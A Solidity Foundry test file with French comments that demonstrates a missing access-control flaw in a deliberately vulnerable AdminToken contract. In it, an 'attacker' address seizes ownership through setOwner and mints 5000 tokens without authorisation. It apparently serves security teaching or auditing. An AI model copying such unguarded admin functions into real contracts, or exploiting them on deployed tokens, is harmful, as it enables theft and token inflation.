
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../contracts/vulnerable/AdminToken.sol";

contract AccessControlTest is Test {
    AdminToken token;

    address owner = address(0x1111);
    address attacker = address(0x2222);

    function setUp() public {
        vm.prank(owner);
        token = new AdminToken(1000);
    }

    function testUnauthorizedOwnerChange() public {
        // L'attaquant devient propriétaire
        vm.prank(attacker);
        token.setOwner(attacker);

        assertEq(token.owner(), attacker);
    }

    function testUnauthorizedMint() public {
        uint256 supplyBefore = token.totalSupply();

        // L'attaquant crée 5000 tokens sans autorisation
        vm.prank(attacker);
        token.mint(attacker, 5000);

        assertEq(token.balanceOf(attacker), 5000);
        assertEq(token.totalSupply(), supplyBefore + 5000);
    }
}
